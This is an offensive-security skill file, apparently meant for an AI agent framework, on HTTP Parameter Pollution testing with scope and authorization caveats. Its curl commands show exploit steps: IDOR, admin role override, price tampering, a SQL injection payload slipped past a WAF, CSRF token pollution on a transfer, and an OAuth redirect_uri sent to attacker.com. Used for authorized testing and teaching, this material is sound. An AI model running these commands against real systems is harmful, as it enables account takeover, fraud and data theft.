---
name: offensive-parameter-pollution
description: 'Exploits HTTP Parameter Pollution (HPP) — sending the same parameter name more
  than once so two layers of a stack disagree about which value counts, turning a parsing
  quirk into access-control bypass, WAF evasion, price/quantity tampering, IDOR, CSRF-token
  and OAuth redirect_uri abuse. Covers server-side vs client-side HPP, the per-framework
  precedence table (ASP.NET first-wins, PHP last-wins, Flask arrays, Express qs), array-notation
  and parameter-cloaking tricks, and pollution beyond the query string (POST body, JSON
  duplicate keys, cookies, headers, GraphQL aliases/variables, WebSocket). Terminal-first with
  curl proofs that reveal the API-gateway-vs-backend precedence gap. Use when testing parameter
  handling, chasing an authz/precedence bug, or bypassing a WAF via duplicate parameters.
  Activates for parameter pollution, HPP, duplicate parameter, precedence gap, redirect_uri,
  and gateway vs backend.

  '
domain: cybersecurity
subdomain: web-application-security
tags:
- HPP
- parameter-pollution
- precedence-gap
- access-control-bypass
- WAF-bypass
- OAuth
- IDOR
- GraphQL
- ATT&CK-T1190
- ATT&CK-T1027
- OWASP-A03
version: 1.0.0
author: 'Kai Aizen (SnailSploit/Claude-Red, MIT) — re-authored for Hannibal'
license: MIT
source: https://github.com/SnailSploit/offensive-checklist/blob/main/parameter-pollution.md
mitre_attack:
- T1190
- T1027
owasp:
- A03:2021-Injection
related_skills:
- offensive-waf-bypass
- hunt-http-smuggling
- hunt-idor
- hunt-oauth
---
# Offensive: HTTP Parameter Pollution (HPP)

## When to Use

Use this skill when a web application or API passes a request through more than one layer — a
CDN, a WAF, an API gateway, a reverse proxy, then the backend framework — and you want to make
those layers disagree about the value of a parameter. HPP sends the *same parameter name
multiple times* (`id=123&id=999`); because frameworks resolve duplicates differently
(first-wins, last-wins, array, concatenation), a security check on one layer can validate the
benign value while the layer that acts on the request uses the malicious one. That precedence
gap becomes access-control bypass, WAF evasion, IDOR, price/quantity tampering, CSRF-token
bypass, or OAuth `redirect_uri` takeover.

High-value targets:

- **Multi-layer stacks** — anything behind an API gateway or CDN/WAF (Kong, APIGEE, AWS API
  Gateway, Cloudflare) in front of a different backend framework: the classic first-wins gateway
  vs last-wins backend split.
- **Security-relevant parameters** — `role`, `admin`, `user`/`id`, `amount`, `price`, `token`,
  `redirect_uri`, `url` — where overriding the value crosses a trust boundary.
- **Auth/redirect flows** — OAuth/SAML, password reset, and CSRF-protected actions where a
  duplicated parameter desyncs validation from use.

**Authorization:** only test in-scope applications. HPP against payment, transfer, or admin
endpoints can move money or change state — use test accounts and a staging environment where
available, and confirm the endpoints are in written scope before sending duplicates.

## Prerequisites

- `curl` (precise control over duplicate params in query, body, and headers).
- Burp Suite / ZAP with Repeater and **Param Miner** for hidden-parameter discovery.
- Knowledge (or a probe) of the backend framework and any gateway/proxy in front of it.
- `Schemathesis` for fuzzing OpenAPI-defined endpoints' duplicate-field handling.
- Test accounts at two privilege levels to prove authz bypass safely.

## The Precedence Gate (read first — non-negotiable)

**HPP is only a finding when two layers demonstrably resolve the duplicate differently and that
gap crosses a security boundary.** This is the grounding discipline: a duplicated parameter that
both layers treat the same way is a curiosity, not a vulnerability.

**NOT a finding:**
- The app "accepts" `?id=1&id=2` — every framework accepts duplicates; that alone proves nothing.
- A response changes with duplicates but the effect stays within your own authorized data/state.
- A guess that "the gateway uses first and the backend uses last" with no observed differential.

**IS a finding:**
- A demonstrated precedence gap: the *validated/logged* value differs from the *acted-on* value,
  and that difference yields access you should not have (another user's record, an admin action,
  a bypassed WAF rule, a manipulated price, a hijacked redirect).
- A reproducible before/after: benign single-param request is denied/safe; the polluted request
  is allowed/exploited.

If both layers agree, or the effect stays inside your own authorization, keep testing; do not report.

## Workflow

### Step 1 — Fingerprint parameter-handling behavior
Establish how the stack resolves a duplicate before weaponizing it.
```bash
# Send two distinguishable values and observe which one the response reflects/acts on
curl -sG "https://target.com/echo" --data-urlencode "p=AAA" --data-urlencode "p=BBB"
# Repeat in the POST body and in JSON to compare layers
curl -s "https://target.com/echo" -d "p=AAA" -d "p=BBB"
curl -s "https://target.com/api/echo" -H 'Content-Type: application/json' --data '{"p":"AAA","p":"BBB"}'
```
Map the result to the framework using the Precedence Reference below (ASP.NET/JSP first-wins,
PHP/Apache last-wins, Flask arrays, Perl CGI comma-concatenation). Different answers from the
query vs body vs JSON path is itself the signal of a multi-layer gap.

### Step 2 — Locate a security-relevant parameter and a second layer
Find parameters that gate access or value, and confirm a gateway/proxy sits in front.
```bash
# Discover hidden/duplicate-sensitive params
# (Burp Param Miner: "Guess params" on the request)
curl -sI "https://target.com/api/user?id=1" | grep -iE 'via|x-cache|server|cf-ray|x-amz-apigw'
```
`Via`, `X-Amz-Apigw-Id`, `cf-ray`, or an `X-Cache` header indicates a proxy/gateway ahead of the
backend — the precondition for a precedence gap.

### Step 3 — Exploit access-control / precedence gaps
Put the malicious value in the position the *acting* layer honors while the *checking* layer sees
the benign one.
```bash
# IDOR via gateway-first / backend-last id resolution
curl -s "https://target.com/api/user?id=<MY_ID>&id=<VICTIM_ID>" -H "Authorization: Bearer $TOK"
# Role/permission override
curl -sG "https://target.com/admin" --data-urlencode "role=user" --data-urlencode "role=admin"
# Price / quantity tampering (validate=first, charge=last)
curl -s "https://shop.target.com/checkout" -d "price=100" -d "price=1" -b "$SESSION"
```

### Step 4 — Bypass a WAF or CSRF/anti-automation control
```bash
# WAF inspects the first value, backend concatenates/uses the last -> injection slips through
curl -sG "https://target.com/search" --data-urlencode "q=safe" --data-urlencode "q=' OR 1=1-- -"
# CSRF token pollution: duplicate the token so validation passes but the action uses attacker data
curl -s "https://target.com/transfer" -d "token=$VALID" -d "token=x" -d "amount=1000" -b "$SESSION"
```
This is the HPP arm of `offensive-waf-bypass`: the same divergence that beats access control
also carries injection payloads past a first-value-only WAF.

### Step 5 — OAuth / redirect and multi-context pollution
```bash
# Duplicate redirect_uri: gateway validates the allowlisted one, backend redirects to the last
curl -si "https://target.com/oauth/authorize?client_id=$CID&redirect_uri=https://app.target.com/cb&redirect_uri=https://attacker.com/cb"
```
Also test non-query contexts where proxies and the app diverge:
```
Cookie: role=user; role=admin
X-Forwarded-Proto: http
X-Forwarded-Proto: https
```

### Step 6 — Array-notation, cloaking, and API-shaped pollution
Frameworks parse array/index notation and encoded names inconsistently — a rich divergence source.
```bash
# Array-notation confusion (PHP wants []; Express qs is lenient; Rails uses indices)
curl -sG "https://target.com/f" --data-urlencode "p=single" --data-urlencode "p[]=arr" --data-urlencode "p[0]=idx"
# Parameter cloaking: encode the name so one layer normalizes it and the other does not
curl -sG "https://target.com/f" --data-urlencode "param=safe" --data-urlencode "par%61m=evil"
```
For GraphQL, alias-spam to bypass per-operation rate limits, and duplicate variables:
```graphql
query { a: user(id:1){email}  b: user(id:2){email}  c: user(id:3){email} }
query ($id:Int!, $id:Int!) { user(id:$id){ name } }
```
For WebSocket upgrades, pollute the upgrade URL (`?token=valid&token=evil&room=1&room=admin`).

### Step 7 — Confirm the gap and its impact
Reproduce the before/after: the single-parameter request is denied/safe; the polluted request
is allowed/exploited, and the effect reaches data or actions outside your authorization.

## Precedence Reference

| Stack | Duplicate resolution | Attacker places payload in |
|-------|----------------------|----------------------------|
| ASP.NET / IIS | First occurrence | second position (if backend acts on it) |
| PHP / Apache | Last occurrence | last position |
| JSP / Tomcat | First occurrence | second position |
| Perl CGI / Apache | Comma-concatenated | either — smuggle via the delimiter |
| Python / Flask | Array of all values | app's `[0]`/`[-1]` choice decides |
| Node.js / Express | First (querystring) or last/array (qs) | depends on `query parser` setting |
| Spring MVC / Boot | Often collected into a list | app's list-index choice |
| JSON parsers | Usually last-wins | last duplicate key |

The exploit is the *gap between two rows*: e.g. an AWS API Gateway (first) in front of a PHP
backend (last) means `id=mine&id=victim` validates as yours and executes as the victim's.

## Validation Gate (before reporting)

1. **What did you actually establish?** A demonstrated precedence gap — the validated/logged
   value differs from the acted-on value — with a concrete before/after, not just "duplicates
   are accepted."
2. **What does the victim lose?** Map to impact: IDOR/authz bypass (other users' data), WAF
   bypass (injection delivery), payment tampering (money), OAuth redirect (account takeover),
   or rate-limit bypass (enumeration). State severity accordingly.
3. **Reproducible in scope?** The polluted request reliably reproduces the effect on an in-scope
   endpoint, and a second tester can repeat the single-vs-polluted differential.

## Key Concepts

| Term | Definition |
|------|-----------|
| **HPP** | Sending a parameter name more than once to exploit inconsistent duplicate handling |
| **Precedence gap** | Two layers resolve the duplicate differently (first vs last vs array) |
| **Server-side HPP** | The server/backend's duplicate handling is the exploited divergence |
| **Client-side HPP** | Injected params flow into client-side code that builds further requests/URLs |
| **Parameter cloaking** | Encoding/case-varying a parameter name so layers normalize it differently |
| **Array-notation confusion** | `p=` vs `p[]=` vs `p[0]=` parsed differently across frameworks |

## Tools & Systems

- **curl** — exact placement of duplicate parameters in query, body, JSON, cookies, and headers.
- **Burp Suite (Repeater + Param Miner)** — replay precedence tests and discover hidden params.
- **OWASP ZAP** — HTTP fuzzer for systematic duplicate-parameter testing.
- **Schemathesis** — fuzz OpenAPI-defined endpoints for duplicate-field handling.
- **Two test accounts** — prove authz bypass (access another principal's data) safely.

## Common Pitfalls

- **"Duplicates accepted" = finding.** Every framework accepts duplicates; you need a *gap* that
  crosses a security boundary (see the Precedence Gate).
- **No second layer.** Without a gateway/proxy/WAF in front, first-vs-last is just the one
  framework's rule — confirm a multi-layer stack exists.
- **Effect within your own authorization.** Changing your own data with duplicates is not a
  vulnerability; the value must reach another principal's data or a privileged action.
- **Assuming precedence instead of proving it.** Framework tables are starting points; the actual
  proxy/backend pair may differ — always demonstrate the differential.
- **Breaking the request.** Array-notation and cloaking can make one layer reject the request
  entirely; verify the exploited effect, not just a changed response.
- **State-changing tests on production.** Price/transfer/admin pollution moves real state — use
  test accounts/staging and stay in scope.

## Related Skills & Chains

- **offensive-waf-bypass** — HPP is a primary WAF-evasion primitive; this skill is its engine.
- **hunt-http-smuggling** — the deeper form of request-parsing desync (CL.TE/TE.CL) between proxy
  and origin; HPP is its parameter-level cousin.
- **hunt-idor** — gateway-vs-backend `id` precedence is a direct route to IDOR.
- **hunt-oauth** — duplicate `redirect_uri`/`state` pollution enables OAuth redirect takeover.

---
*Adapted under MIT from Claude-Red (github.com/SnailSploit/Claude-Red, author Kai Aizen /
SnailSploit) and the offensive-checklist parameter-pollution notes, re-authored into Hannibal's
skill format. Techniques synthesized from public research — OWASP HPP guidance, PortSwigger
research, and disclosed gateway-vs-backend precedence and OAuth `redirect_uri` writeups.*
